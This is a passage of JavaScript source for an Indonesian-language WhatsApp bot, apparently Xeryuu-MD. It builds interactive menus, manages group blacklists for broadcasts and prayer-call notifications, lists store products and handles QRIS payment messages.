    const sendCompatibilityMentionReply = async (name1, name2, jid1 = '', jid2 = '') => {
      const result = funMenu.scoreCompatibility(name1, name2)
      const normalizeMentionJid = value => String(value || '').trim().replace(/:\d+(?=@)/, '')
      const rawPair = [jid1, jid2].map(normalizeMentionJid).filter(jid => /@(s\.whatsapp\.net|c\.us|lid)$/i.test(jid))
      const mentions = [...new Set(rawPair)]

      if (mentions.length !== 2) return replyV1(result.text)

      const mentionTokens = mentions.map(jid => xeryuuMentionToken(jid))
      const text = `${result.text}\n\n💞 Pengguna yang dipasangkan:\n${mentionTokens[0]} ❤️ ${mentionTokens[1]}`
      return replyV1(text, { mentions, includeSenderMention: false })
    }

    const sendXeryuuImageReply = async (caption, imagePath = 'media/xeryuu.png') => {
      const textContent = String(caption ?? '')
      const imageBuffer = readProjectAsset(imagePath)
      if (Buffer.isBuffer(imageBuffer) && imageBuffer.length) {
        try {
          return await conn.sendMessage(m.chat, {
            image: imageBuffer,
            caption: textContent,
            mentions: [m.sender].filter(Boolean)
          }, { quoted: m })
        } catch (error) {
          console.warn('[XERYUU IMAGE REPLY FALLBACK]', error?.message || error)
        }
      }
      return replyV1(textContent)
    }

    const sendXeryuuMenuArtwork = async (label, imagePath = 'media/xeryuu.png') => {
      const imageBuffer = readProjectAsset(imagePath)
      if (!Buffer.isBuffer(imageBuffer) || !imageBuffer.length) return false
      const title = String(label || 'XERYUU MENU').replace(/[\r\n]+/g, ' ').trim().slice(0, 60)
      try {
        await conn.sendMessage(m.chat, {
          image: imageBuffer,
          caption:
          `${title}\n` +
            ` Xeryuu-MD V18 × Sendrich\n` +
            ` Created by: XnalzNotDev\n` +
            `\n\n` +
            `Pilih fitur dari menu yang dikirim setelah gambar ini.`
        }, { quoted: m })
        return true
      } catch (error) {
        console.warn(`[XERYUU MENU ARTWORK:${title}]`, error?.message || error)
        return false
      }
    }

    const sendWaQuickReplyMenu = async ({ text, footer = 'Xeryuu-Md V18 × Sendrich • Store', buttons = [], fallbackText = '', imageBuffer = null, imageTitle = 'XERYUU-MD V18 × SENDRICH', useDefaultImage = true }) => {
      const menuButtons = buttons.slice(0, 10).map(button => {
        const url = String(button?.url || '').trim()
        if (/^https:\/\//i.test(url)) {
          return {
            name: 'cta_url',
            buttonParamsJson: JSON.stringify({
              display_text: String(button.title || 'Buka tautan').slice(0, 25),
              url,
              merchant_url: url
            })
          }
        }
        return {
          name: 'quick_reply',
          buttonParamsJson: JSON.stringify({
            display_text: String(button?.title || 'Pilih').slice(0, 25),
            id: String(button?.id || `${prefix}store`)
          })
        }
      })
      const fallback = fallbackText || `${text}\n\nJika tombol tidak muncul, gunakan perintah yang tertulis pada menu.`

      let artworkMedia = {}
      const effectiveImageBuffer = Buffer.isBuffer(imageBuffer) && imageBuffer.length
        ? imageBuffer
        : (useDefaultImage ? readProjectAsset('media/xeryuu.png') : null)
      if (Buffer.isBuffer(effectiveImageBuffer) && effectiveImageBuffer.length) {
        try {
          artworkMedia = await prepareWAMessageMedia({ image: effectiveImageBuffer }, { upload: conn.waUploadToServer })
        } catch (mediaError) {
          console.warn('[XERYUU MENU IMAGE PREPARE]', mediaError?.message || mediaError)
        }
      }

      try {
        const waMessage = generateWAMessageFromContent(m.chat, {
          viewOnceMessage: {
            message: {
              messageContextInfo: {
                deviceListMetadata: {},
                deviceListMetadataVersion: 2
              },
              interactiveMessage: proto.Message.InteractiveMessage.fromObject({
                ...(artworkMedia?.imageMessage ? {
                  header: proto.Message.InteractiveMessage.Header.fromObject({
                    title: String(imageTitle || 'XERYUU-MD V18 × SENDRICH').slice(0, 60),
                    hasMediaAttachment: true,
                    ...artworkMedia
                  })
                } : {}),
                body: proto.Message.InteractiveMessage.Body.fromObject({ text: String(text || '') }),
                footer: proto.Message.InteractiveMessage.Footer.fromObject({ text: String(footer || '') }),
                nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                  buttons: menuButtons,
                  messageParamsJson: '{}'
                })
              })
            }
          }
        }, { quoted: m, userJid: m.sender })

        await conn.relayMessage(m.chat, waMessage.message, { messageId: waMessage.key.id })
        return waMessage
      } catch (err) {
        console.error('[WHATSAPP QUICK REPLY MENU]', err?.stack || err)
        return useDefaultImage ? sendXeryuuImageReply(fallback) : replyV1(fallback)
      }
    }

    const sendWaListMenu = async ({
      text,
      title = 'Pilih layanan',
      footer = 'Xeryuu-Md V18 × Sendrich • Store',
      sections = [],
      fallbackText = '',
      artworkKey = '',
      imageBuffer = null
    }) => {
      const safeSections = []
      let remainingRows = 10

      for (const section of sections) {
        if (remainingRows <= 0) break
        const rows = (Array.isArray(section?.rows) ? section.rows : [])
          .slice(0, remainingRows)
          .map(row => ({
            title: String(row.title || 'Pilihan').replace(/[\r\n]/g, ' ').slice(0, 24),
            description: String(row.description || '').replace(/[\r\n]/g, ' ').slice(0, 72),
            id: String(row.id || `${prefix}store`).slice(0, 256)
          }))
        if (!rows.length) continue
        safeSections.push({
          title: String(section.title || 'Pilihan tersedia').replace(/[\r\n]/g, ' ').slice(0, 24),
          rows
        })
        remainingRows -= rows.length
      }

      const plainFallback = fallbackText ||
        `${text || ''}\n\nJika daftar pilihan tidak muncul, ketik perintah yang tertera pada menu.`
        if (!safeSections.length) {
          return sendXeryuuImageReply(plainFallback)
        }

      let artworkMedia = {}
      const artworkName = String(artworkKey || '').toLowerCase()
      const directArtwork = Buffer.isBuffer(imageBuffer) && imageBuffer.length
        ? imageBuffer
        : (artworkName && STORE_ARTWORK_FILES[artworkName]
            ? readProjectAsset(STORE_ARTWORK_FILES[artworkName])
            : readProjectAsset('media/xeryuu.png'))
      if (Buffer.isBuffer(directArtwork) && directArtwork.length) {
        try {
          artworkMedia = await prepareWAMessageMedia(
            { image: directArtwork },
            { upload: conn.waUploadToServer }
          )
        } catch (mediaError) {
          console.error(`[STORE ARTWORK PREPARE:${artworkName || 'custom'}]`, mediaError?.message || mediaError)
          artworkMedia = {}
        }
      }

      try {
        const waMessage = generateWAMessageFromContent(m.chat, {
          viewOnceMessage: {
            message: {
              messageContextInfo: {
                deviceListMetadata: {},
                deviceListMetadataVersion: 2
              },
              interactiveMessage: proto.Message.InteractiveMessage.fromObject({
                header: proto.Message.InteractiveMessage.Header.fromObject({
                  title: String(title || 'Pilih layanan').slice(0, 60),
                  hasMediaAttachment: Boolean(artworkMedia?.imageMessage),
                  ...artworkMedia
                }),
                body: proto.Message.InteractiveMessage.Body.fromObject({ text: String(text || '') }),
                footer: proto.Message.InteractiveMessage.Footer.fromObject({ text: String(footer || '') }),
                nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                  buttons: [{
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: String(title || 'Pilih layanan').slice(0, 20),
                      sections: safeSections
                    })
                  }],
                  messageParamsJson: '{}'
                })
              })
            }
          }
        }, { quoted: m, userJid: m.sender })

        await conn.relayMessage(m.chat, waMessage.message, { messageId: waMessage.key.id })
        return waMessage
      } catch (error) {
        console.error('[WHATSAPP STORE LIST]', error?.stack || error)
        return sendXeryuuImageReply(plainFallback)
      }
    }

    const sendXeryuuCategoryPicker = async (page = 1) => {
      const mainRows = [
        { title: '📖 All Menu', description: 'Lihat seluruh daftar fitur Xeryuu-MD', id: `${prefix}allmenu` },
        { title: '💰 Sewa Bot', description: 'Paket dan durasi sewa bot', id: `${prefix}sewabomenu` },
        { title: '👑 Owner', description: 'Hubungi pemilik bot', id: `${prefix}owner` },
        { title: '🛍️ Website Store', description: 'Katalog layanan dan produk digital', id: `${prefix}store` },
        { title: '💝 Donasi', description: 'Dukung pengembangan Xeryuu-MD', id: `${prefix}donasi` }
      ]
      const firstCategoryRows = [
        { title: '🤖 Menu AI · 25', description: 'AI, chat, dan text-to-speech', id: `${prefix}aimenu` },
        { title: '🎌 Menu Anime · 4', description: 'Fitur gambar dan pencarian anime', id: `${prefix}animemenu` },
        { title: '🛡️ Menu Antilink · 37', description: 'Keamanan dan proteksi grup', id: `${prefix}antilinkmenu` },
        { title: '📥 Menu Downloader', description: 'Download media dari berbagai platform', id: `${prefix}downloadmenu` },
        { title: '📂 Kategori Lainnya', description: 'Game, RPG, editing, stalk, dan lainnya', id: `${prefix}menucategories2` }
      ]
      const secondCategoryRows = [
        { title: '🎮 Menu Game', description: 'Game dan permainan interaktif', id: `${prefix}gamemenu` },
        { title: '🧙 Menu RPG', description: 'RPG klasik dan ekonomi virtual Xeryuu', id: `${prefix}rpgmenu` },
        { title: '🔮 Menu Primbon', description: 'Fitur primbon dan kecocokan', id: `${prefix}primbonmenu` },
        { title: '🎨 Menu Editing', description: 'Editing gambar dan media', id: `${prefix}editingmenu` },
        { title: '🔎 Menu Stalk', description: 'Pencarian dan informasi akun', id: `${prefix}stalkmenu` },
        { title: '📰 Menu Berita', description: 'Berita dan informasi terbaru', id: `${prefix}beritamenu` },
        { title: '🖼️ Menu Ephoto', description: 'Efek teks dan gambar', id: `${prefix}ephotomenu` },
        { title: '🕌 Menu Islamic', description: 'Fitur islami', id: `${prefix}islamicmenu` },
        { title: '💬 Menu Quotes', description: 'Kutipan dan kata-kata', id: `${prefix}quotesmenu` },
        { title: '➡️ Kategori Berikutnya', description: 'Convert, Fun, Maker, dan lainnya', id: `${prefix}menucategories3` }
      ]
      const thirdCategoryRows = [
        { title: '🔄 Menu Convert', description: 'Konversi file dan media', id: `${prefix}convertmenu` },
        { title: '🎭 Menu Fun', description: 'Hiburan SFW, matematika, fakta, dan reaksi anime', id: `${prefix}funmenu` },
        { title: '🧩 Menu Maker', description: 'Pembuat konten dan generator', id: `${prefix}makermenu` },
        { title: '🪄 Menu Jasher', description: 'Fitur tambahan Jasher', id: `${prefix}jashermenu` },
        { title: '🛍️ Website Store', description: 'Kembali ke katalog produk', id: `${prefix}store` },
        { title: '📖 Menu Utama', description: 'Kembali ke kategori utama', id: `${prefix}menukategori` }
      ]

      const selectedPage = Math.max(1, Math.min(3, Number(page) || 1))
      const sections = selectedPage === 1
        ? [
          { title: 'Menu Utama', rows: mainRows },
          { title: 'Kategori Tersedia', rows: firstCategoryRows }
        ]
        : [
          {
            title: selectedPage === 2 ? 'Kategori Lainnya' : 'Kategori Tambahan',
            rows: selectedPage === 2 ? secondCategoryRows : thirdCategoryRows
          }
        ]
      const title = selectedPage === 1 ? '📂 Lihat Kategori' : selectedPage === 2 ? '📂 Kategori Lainnya' : '📂 Kategori Tambahan'
      const body = selectedPage === 1
        ? `👋 Hai ${pushname || 'pengguna'}!\n\nSelamat datang di *Xeryuu-MD V18 × Sendrich*.\nPilih kategori untuk membuka fitur yang kamu butuhkan.`
        : `📂 *KATEGORI MENU XERYUU-MD*\n\nPilih salah satu kategori di bawah. Kamu bisa kembali ke Menu Utama dari pilihan yang tersedia.`
      const fallbackRows = sections.flatMap(section => section.rows).map(row => `• ${row.title}: ${row.id}`).join('\n')
      return sendWaListMenu({
        text: body,
        title,
        footer: 'Xeryuu-MD V18 • Created by XnalzNotDev',
        sections,
        artworkKey: '',
        fallbackText: `${body}\n\n${fallbackRows}`
      })
    }

    const BROADCAST_GROUP_CACHE_TTL_MS = 5 * 60 * 1000
    let broadcastGroupCache = null
    let broadcastGroupCacheAt = 0
    let broadcastGroupFetchPromise = null
    let broadcastGroupRetryAt = 0
    const getBroadcastGroups = async ({ force = false } = {}) => {
      const publishCache = () => {
        if (broadcastGroupCache)
          global.broadcastGroupsCache = { groups: broadcastGroupCache, fetchedAt: broadcastGroupCacheAt }
      }
      const now = Date.now()
      if (!force && broadcastGroupCache && now - broadcastGroupCacheAt < BROADCAST_GROUP_CACHE_TTL_MS) {
        publishCache()
        return broadcastGroupCache
      }
      if (!force && now < broadcastGroupRetryAt && broadcastGroupCache) {
        publishCache()
        return broadcastGroupCache
      }
      if (broadcastGroupFetchPromise) return broadcastGroupFetchPromise
      broadcastGroupFetchPromise = (async () => {
        try {
          const activeSocket = global.mainSocket || conn
          if (!activeSocket || typeof activeSocket.groupFetchAllParticipating !== 'function')
          throw new Error('Koneksi WhatsApp belum siap untuk memuat daftar grup.')
          const fetched = await activeSocket.groupFetchAllParticipating()
          if (!fetched || typeof fetched !== 'object' || Array.isArray(fetched))
            throw new Error('Respons daftar grup tidak valid')
          broadcastGroupCache = fetched
          broadcastGroupCacheAt = Date.now()
          broadcastGroupRetryAt = 0
          publishCache()
          return fetched
        } catch (error) {
          const message = String(error?.message || error)
          if (/rate-overlimit|rate[ -]?limit|over-limit|too many requests|\b429\b/i.test(message) || error?.data === 429) {
            broadcastGroupRetryAt = Date.now() + 60 * 1000
            console.warn('[BROADCAST BLACKLIST] WhatsApp rate-limit; memakai cache grup yang tersedia.')
          }
          publishCache()
          if (broadcastGroupCache) return broadcastGroupCache
          throw error
        } finally {
          broadcastGroupFetchPromise = null
        }
      })()
      return broadcastGroupFetchPromise
    }

    const sendBlacklistBroadcastMenu = async (requestedPage = 1, notice = '') => {
      const groupObject = await getBroadcastGroups()
      const groups = Object.entries(groupObject || {})
        .map(([jid, meta]) => ({
          jid,
          subject: String(meta?.subject || meta?.name || 'Grup tanpa nama').replace(/[\r\n]+/g, ' ').trim()
        }))
        .sort((a, b) => a.subject.localeCompare(b.subject, 'id'))

      if (!groups.length) return sendXeryuuImageReply('❌ Bot belum tergabung di grup mana pun.')
      if (!global.db.groups || typeof global.db.groups !== 'object') global.db.groups = {}

      const isBlocked = (jid) => persistentGroupSettings.isGroupBlacklisted(jid, 'blacklistjpm', global.db)
      const blockedCount = groups.filter(({ jid }) => isBlocked(jid)).length
      const pageSize = 7
      const totalPages = Math.max(1, Math.ceil(groups.length / pageSize))
      const parsedPage = Number.parseInt(String(requestedPage ?? '1'), 10) || 1
      const page = Math.max(1, Math.min(totalPages, parsedPage))
      const pageGroups = groups.slice((page - 1) * pageSize, page * pageSize)

      const rows = pageGroups.map(group => {
        const blocked = isBlocked(group.jid)
        return {
          title: `${blocked ? '🚫' : '🟢'} ${group.subject}`.slice(0, 24),
          description: blocked
            ? 'Blacklist aktif • tap untuk izinkan broadcast'
            : 'Broadcast aktif • tap untuk blacklist',
          id: `${prefix}broadcastblacklisttoggle ${page} ${group.jid}`
        }
      })
      if (page > 1) rows.push({
        title: '⬅️ Halaman sebelumnya',
        description: `Kembali ke halaman ${page - 1}`,
        id: `${prefix}blacklistbroadcast ${page - 1}`
      })
      if (page < totalPages) rows.push({
        title: '➡️ Halaman berikutnya',
        description: `Lihat halaman ${page + 1} dari ${totalPages}`,
        id: `${prefix}blacklistbroadcast ${page + 1}`
      })
      rows.push({
        title: '🔄 Muat ulang daftar',
        description: 'Perbarui status blacklist grup',
        id: `${prefix}blacklistbroadcast ${page}`
      })

      const heading = '📣 BLACKLIST BROADCAST GRUP'
      const detail =
        `${heading}\n\n` +
        `${notice ? `${notice}\n\n` : ''}` +
        `Pilih grup dari tombol *Kelola blacklist* untuk mengubah status.\n` +
        `🟢 = boleh menerima broadcast\n` +
        `🚫 = masuk blacklist dan dilewati saat broadcast\n\n` +
        `📄 Halaman: ${page}/${totalPages}\n` +
        `👥 Total grup: ${groups.length}\n` +
        `🚫 Grup blacklist: ${blockedCount}\n\n` +
        `Perubahan disimpan ke database bot.`

      const manualRows = pageGroups.map(group =>
        `• ${isBlocked(group.jid) ? '🚫' : '🟢'} ${group.subject}\n  ${prefix}broadcastblacklisttoggle ${page} ${group.jid}`
      ).join('\n')
      const fallbackText =
        `${detail}\n\nDaftar manual halaman ${page}:\n${manualRows}\n\n` +
        (page > 1 ? `Halaman sebelumnya: ${prefix}blacklistbroadcast ${page - 1}\n` : '') +
        (page < totalPages ? `Halaman berikutnya: ${prefix}blacklistbroadcast ${page + 1}` : '')

      return sendWaListMenu({
        text: detail,
        title: 'Kelola blacklist',
        footer: 'Xeryuu-MD V18 • Blacklist Broadcast',
        sections: [{ title: `Grup • halaman ${page}/${totalPages}`.slice(0, 24), rows }],
        imageBuffer: readProjectAsset('media/xeryuu.png'),
        fallbackText
      })
    }

    const ADZAN_GROUP_CACHE_TTL_MS = 5 * 60 * 1000
    let adzanGroupObjectCache = null
    let adzanGroupObjectCacheAt = 0
    let adzanGroupObjectCacheSource = ''
    let adzanGroupFetchPromise = null
    let adzanGroupFetchRetryAt = 0
    let adzanGroupLastFetchError = ''

    const sanitizeAdzanGroupObject = value => Object.fromEntries(
      Object.entries(value && typeof value === 'object' ? value : {})
        .filter(([jid]) => String(jid).endsWith('@g.us'))
    )

    const getAdzanFilterGroupObject = async () => {
      const now = Date.now()
      const sharedCache = global.participatingGroupsCache
      const sharedData = sharedCache?.data
      const sharedFetchedAt = Number(sharedCache?.fetchedAt) || 0

      if (sharedData && typeof sharedData === 'object' && sharedFetchedAt > 0 &&
        now - sharedFetchedAt < ADZAN_GROUP_CACHE_TTL_MS) {
          const sanitized = sanitizeAdzanGroupObject(sharedData)
          adzanGroupObjectCache = sanitized
          adzanGroupObjectCacheAt = sharedFetchedAt
          adzanGroupObjectCacheSource = 'shared-cache'
          return { groupObject: sanitized, source: 'shared-cache' }
        }

      if (adzanGroupObjectCache !== null && now - adzanGroupObjectCacheAt < ADZAN_GROUP_CACHE_TTL_MS) {
        return { groupObject: adzanGroupObjectCache, source: adzanGroupObjectCacheSource || 'cache' }
      }
      if (adzanGroupFetchPromise) return adzanGroupFetchPromise
      if (now < adzanGroupFetchRetryAt) {
        throw new Error(adzanGroupLastFetchError || 'WhatsApp sedang membatasi permintaan daftar grup. Coba kembali setelah sekitar 1 menit.')
      }

      adzanGroupFetchPromise = (async () => {
        try {
          if (!conn || typeof conn.groupFetchAllParticipating !== 'function') {
            throw new Error('Koneksi WhatsApp belum siap untuk memuat daftar grup.')
          }
          const fetched = await conn.groupFetchAllParticipating()
          if (!fetched || typeof fetched !== 'object') {
            throw new Error('WhatsApp mengembalikan daftar grup dengan format tidak valid.')
          }
          const sanitized = sanitizeAdzanGroupObject(fetched)
          const fetchedAt = Date.now()
          adzanGroupObjectCache = sanitized
          adzanGroupObjectCacheAt = fetchedAt
          adzanGroupObjectCacheSource = 'live'
          adzanGroupFetchRetryAt = 0
          adzanGroupLastFetchError = ''
          global.participatingGroupsCache = { data: sanitized, fetchedAt }
          return { groupObject: sanitized, source: 'live' }
        } catch (error) {
          const errorText = String(error?.message || error || '')
          const rateLimited = /rate-overlimit|rate[ -]?limit|too many requests|\b429\b/i.test(errorText)

          if (adzanGroupObjectCache !== null && Object.keys(adzanGroupObjectCache).length) {
            adzanGroupObjectCacheAt = Date.now()
            adzanGroupObjectCacheSource = 'stale-cache'
            return { groupObject: adzanGroupObjectCache, source: 'stale-cache' }
          }
          if (sharedData && typeof sharedData === 'object' && Object.keys(sharedData).length) {
            const sanitized = sanitizeAdzanGroupObject(sharedData)
            adzanGroupObjectCache = sanitized
            adzanGroupObjectCacheAt = Date.now()
            adzanGroupObjectCacheSource = 'stale-cache'
            return { groupObject: sanitized, source: 'stale-cache' }
          }

          const localGroups = {}
          for (const [jid, group] of Object.entries(global.db?.groups || {})) {
            if (!String(jid).endsWith('@g.us')) continue
            const chat = global.db?.chats?.[jid]
            const fallbackName = group?.name || group?.subject || chat?.name || chat?.subject
            localGroups[jid] = {
              subject: String(fallbackName || `Grup ${String(jid).split('@')[0].slice(-8)}`)
            }
          }
          if (Object.keys(localGroups).length) {
            adzanGroupObjectCache = localGroups
            adzanGroupObjectCacheAt = Date.now()
            adzanGroupObjectCacheSource = 'database'
            return { groupObject: localGroups, source: 'database' }
          }

          if (rateLimited) {
            adzanGroupFetchRetryAt = Date.now() + 60_000
            adzanGroupLastFetchError = 'WhatsApp sedang membatasi permintaan daftar grup (rate-overlimit), dan cache/database grup belum tersedia. Coba kembali setelah sekitar 1 menit.'
            throw new Error(adzanGroupLastFetchError)
          }
          throw error
        } finally {
          adzanGroupFetchPromise = null
        }
      })()
      return adzanGroupFetchPromise
    }

    const sendAdzanBlacklistMenu = async (requestedPage = 1, notice = '') => {
      const groupResult = await getAdzanFilterGroupObject()
      const groupObject = groupResult.groupObject
      const cacheNotice = groupResult.source === 'database'
        ? '⚠️ WhatsApp sedang membatasi permintaan. Daftar sementara diambil dari database lokal; grup yang baru ditambahkan mungkin belum muncul.'
        : groupResult.source === 'stale-cache'
        ? '⚠️ WhatsApp sedang membatasi permintaan. Daftar memakai cache grup terakhir yang berhasil dimuat.'
        : ''
      const displayNotice = [notice, cacheNotice].filter(Boolean).join('\n')
      const groups = Object.entries(groupObject || {})
        .map(([jid, meta]) => ({
          jid,
          subject: String(meta?.subject || meta?.name || 'Grup tanpa nama').replace(/[\r\n]+/g, ' ').trim()
        }))
        .filter(group => group.jid.endsWith('@g.us'))
        .sort((a, b) => a.subject.localeCompare(b.subject, 'id'))

      if (!groups.length) return sendXeryuuImageReply('❌ Bot belum tergabung di grup mana pun.')
      if (!global.db.groups || typeof global.db.groups !== 'object') global.db.groups = {}

      const isBlocked = jid => persistentGroupSettings.isGroupBlacklisted(jid, 'blacklistadzan', global.db)
      const blockedCount = groups.filter(({ jid }) => isBlocked(jid)).length
      const pageSize = 7
      const totalPages = Math.max(1, Math.ceil(groups.length / pageSize))
      const parsedPage = Number.parseInt(String(requestedPage ?? '1'), 10) || 1
      const page = Math.max(1, Math.min(totalPages, parsedPage))
      const pageGroups = groups.slice((page - 1) * pageSize, page * pageSize)

      const rows = pageGroups.map(group => {
        const blocked = isBlocked(group.jid)
        return {
          title: `${blocked ? '🚫' : '🟢'} ${group.subject}`.slice(0, 24),
          description: blocked
            ? 'Filter aktif • tap untuk izinkan adzan'
            : 'Adzan aktif • tap untuk kecualikan grup',
          id: `${prefix}adzanblacklisttoggle ${page} ${group.jid}`
        }
      })
      if (page > 1) rows.push({
        title: '⬅️ Halaman sebelumnya',
        description: `Kembali ke halaman ${page - 1}`,
        id: `${prefix}blacklistadzan ${page - 1}`
      })
      if (page < totalPages) rows.push({
        title: '➡️ Halaman berikutnya',
        description: `Lihat halaman ${page + 1} dari ${totalPages}`,
        id: `${prefix}blacklistadzan ${page + 1}`
      })
      rows.push({
        title: '🔄 Muat ulang daftar',
        description: 'Perbarui status filter notifikasi adzan',
        id: `${prefix}blacklistadzan ${page}`
      })

      const heading = '🕌 FILTER NOTIFIKASI ADZAN'
      const detail =
        `${heading}\n\n` +
        `${displayNotice ? `${displayNotice}\n\n` : ''}` +
        `Pilih grup pada tombol *Kelola filter adzan* untuk mengubah status.\n` +
        `🟢 = notifikasi adzan tetap dikirim\n` +
        `🚫 = notifikasi adzan dikecualikan untuk grup ini\n\n` +
        `📄 Halaman: ${page}/${totalPages}\n` +
        `👥 Total grup: ${groups.length}\n` +
        `🚫 Grup dikecualikan: ${blockedCount}\n\n` +
        `Filter hanya memengaruhi notifikasi Auto Adzan dan penutupan grup otomatis; fitur grup lainnya tidak diubah.`

      const manualRows = pageGroups.map(group =>
        `• ${isBlocked(group.jid) ? '🚫' : '🟢'} ${group.subject}\n  ${prefix}adzanblacklisttoggle ${page} ${group.jid}`
      ).join('\n')
      const fallbackText =
        `${detail}\n\nDaftar manual halaman ${page}:\n${manualRows}\n\n` +
        (page > 1 ? `Halaman sebelumnya: ${prefix}blacklistadzan ${page - 1}\n` : '') +
        (page < totalPages ? `Halaman berikutnya: ${prefix}blacklistadzan ${page + 1}` : '')

      return sendWaListMenu({
        text: detail,
        title: 'Kelola filter adzan',
        footer: 'Xeryuu-MD V18 • Filter Auto Adzan',
        sections: [{ title: `Grup • halaman ${page}/${totalPages}`.slice(0, 24), rows }],
        imageBuffer: readProjectAsset('media/xeryuu.png'),
        fallbackText
      })
    }

    const STORE_ARTWORK_FILES = {
      store: 'media/store/store.jpg',
      nokos: 'media/store/nokos.jpg',
      topup: 'media/store/topup.jpg',
      panel: 'media/store/panel.jpg',
      jadibot: 'media/store/jadibot.jpg',
      sewabot: 'media/store/sewabot.jpg'
    }
    const sendStoreProductSelectionMenu = async (kind = 'all', requestedPage = 1) => {
      const filters = {
        all: { type: null, heading: '🛍️ KATALOG SEMUA PRODUK', title: 'Pilih produk' },
        panel: { type: 'panel', heading: '🖥️ PTERODACTYL PANEL', title: 'Pilih paket panel' },
        jadibot: { type: 'jadibot', heading: '🤖 LAYANAN JADIBOT', title: 'Pilih paket Jadibot' },
        rental: { type: 'rental', heading: '👥 SEWA BOT', title: 'Pilih durasi sewa' }
      }
      const config = filters[String(kind || 'all').toLowerCase()] || filters.all
      const products = storeService.products()
        .filter(product => !config.type || product.type === config.type)
        .sort((a, b) => Number(a.price) - Number(b.price) || a.name.localeCompare(b.name))

      if (!products.length) {
        return replyV1(`📦 Produk belum tersedia untuk kategori ${config.heading.toLowerCase()}. Silakan hubungi owner.`)
      }

      const pageSize = 7
      const totalPages = Math.max(1, Math.ceil(products.length / pageSize))
      const page = Math.max(1, Math.min(totalPages, Math.floor(Number(requestedPage) || 1)))
      const current = products.slice((page - 1) * pageSize, page * pageSize)
      const rows = current.map(product => {
        const duration = product.durationDays ? ` • ${product.durationDays} hari` : ''
        const stock = Number(product.stock) > 0 ? `${product.stock} tersedia` : 'Stok habis'
        const label = product.type === 'panel' ? '🖥️' : product.type === 'jadibot' ? '🤖' : '👥'
        return {
          title: `${label} ${product.name}`.slice(0, 24),
          description: `Rp${storeService.formatMoney(product.price)} • ${stock}${duration}`,
          id: `${prefix}belistore ${product.key}`
        }
      })

      if (page > 1) rows.push({
        title: '⬅️ Halaman sebelumnya',
        description: `Kembali ke halaman ${page - 1}`,
        id: `${prefix}storepage ${config.type || 'all'} ${page - 1}`
      })
      if (page < totalPages) rows.push({
        title: '➡️ Halaman berikutnya',
        description: `Lihat halaman ${page + 1} dari ${totalPages}`,
        id: `${prefix}storepage ${config.type || 'all'} ${page + 1}`
      })
      rows.push({ title: '🏬 Kembali ke Store', description: 'Pilih kategori layanan lain', id: `${prefix}store` })

      const artworkKey = config.type === 'panel' ? 'panel'
        : config.type === 'jadibot' ? 'jadibot'
        : config.type === 'rental' ? 'sewabot'
        : 'store'
      const fallbackLines = current.map(product =>
        `• ${product.name} — Rp${storeService.formatMoney(product.price)} (${Number(product.stock) > 0 ? `${product.stock} stok` : 'habis'})\n  ${prefix}belistore ${product.key}`
      ).join('\n')
      const body =
        `${config.heading}\n\n` +
        `Temukan paket yang sesuai kebutuhanmu.\n\n` +
        `📄 Halaman ${page}/${totalPages} • ${products.length} produk\n` +
        `💳 Harga ditampilkan sebelum checkout. Pesanan baru dianggap lunas setelah pembayaran tervalidasi.`

      return sendWaListMenu({
        text: body,
        title: config.title,
        artworkKey,
        footer: 'Xeryuu Store • Pilih paket dengan mudah',
        sections: [{ title: 'Paket tersedia', rows }],
        fallbackText: `${body}\n\n${fallbackLines}\n\nKetik ${prefix}store untuk kembali ke menu utama.`
      })
    }

    const makeXeryuuReplyContextInfo = () => ({
      isForwarded: true,
      forwardingScore: 256,
      forwardedNewsletterMessageInfo: {
        newsletterJid: '120363426041078526@newsletter',
        newsletterName: '$ cd ./root/¡χηαℓz¿ 彡',
        serverMessageId: -1
      },
      externalAdReply: {
        title: 'XERYUU-MD V18',
        body: 'created by: XnalzNotDev',
        thumbnail: readProjectAsset('media/XeryuMd-thumbnail.jpg'),
        mediaType: 1,
        renderLargerThumbnail: false
      }
    })

    const toStoredWaMessageKey = message => {
      const key = message?.key || message?.message?.key
      if (!key?.id) return null
      return {
        id: String(key.id),
        remoteJid: String(key.remoteJid || m.chat || ''),
        fromMe: key.fromMe !== false,
        ...(key.participant ? { participant: String(key.participant) } : {})
      }
    }

    const persistQrMessageReferences = async (paymentRef, qrMessage, controlMessage) => {
      const ref = String(paymentRef || '').trim()
      if (!ref || typeof depositService.updateMessageReferences !== 'function') return
      try {
        const references = {}
        const qrKey = toStoredWaMessageKey(qrMessage)
        const controlKey = toStoredWaMessageKey(controlMessage)

        if (qrKey) references.qrMessageKey = qrKey
        if (controlKey) references.controlMessageKey = controlKey
        if (qrKey || controlKey) references.messagesDeletedAt = null
        if (Object.keys(references).length) await depositService.updateMessageReferences(ref, references)
      } catch (error) {

        console.error('[QRIS MESSAGE REFERENCES]', ref, error?.message || error)
      }
    }

    const deleteStoredQrMessages = async (transaction, paymentRef = '') => {
      const ref = String(paymentRef || transaction?.merchantRef || '').trim()
      const uniqueKeys = new Map()
      for (const key of [transaction?.qrMessageKey, transaction?.controlMessageKey]) {
        if (!key?.id) continue
        const uniqueKey = `${String(key.remoteJid || m.chat || '')}::${String(key.id)}`
        if (!uniqueKeys.has(uniqueKey)) uniqueKeys.set(uniqueKey, key)
      }
      const keys = [...uniqueKeys.values()]

      if (!keys.length) {
        if (transaction?.messagesDeletedAt) return { deleted: 0, failed: false, alreadyDeleted: true }
        return { deleted: 0, failed: true, missingReferences: true }
      }
      let failed = false
      let deleted = 0
      for (const key of keys) {
        try {
          const jid = String(key.remoteJid || m.chat || '')
          if (!jid) continue
          await conn.sendMessage(jid, { delete: key })
          deleted++
        } catch (error) {
          failed = true
          console.error('[DELETE QRIS MESSAGE]', ref, key?.id, error?.message || error)
        }
      }
      if (!failed && ref && typeof depositService.updateMessageReferences === 'function') {
        try {
          await depositService.updateMessageReferences(ref, {
            qrMessageKey: null,
            controlMessageKey: null,
            messagesDeletedAt: Date.now()
          })
        } catch (error) {
          console.error('[CLEAR QRIS MESSAGE REFERENCES]', ref, error?.message || error)
        }
      }
      return { deleted, failed }
    }

    const sendTransactionControlInteractive = async ({
      text,
      controlText = '',
      imageCaption = '',
      footer,
      buttons = [],
      fallbackText = '',
      imageBuffer = null
    }) => {
      const nativeButtons = buttons.slice(0, 3).map(button => ({
        name: 'quick_reply',
        buttonParamsJson: JSON.stringify({
          display_text: String(button.title || 'Pilih').slice(0, 25),
          id: String(button.id || `${prefix}store`)
        })
      }))

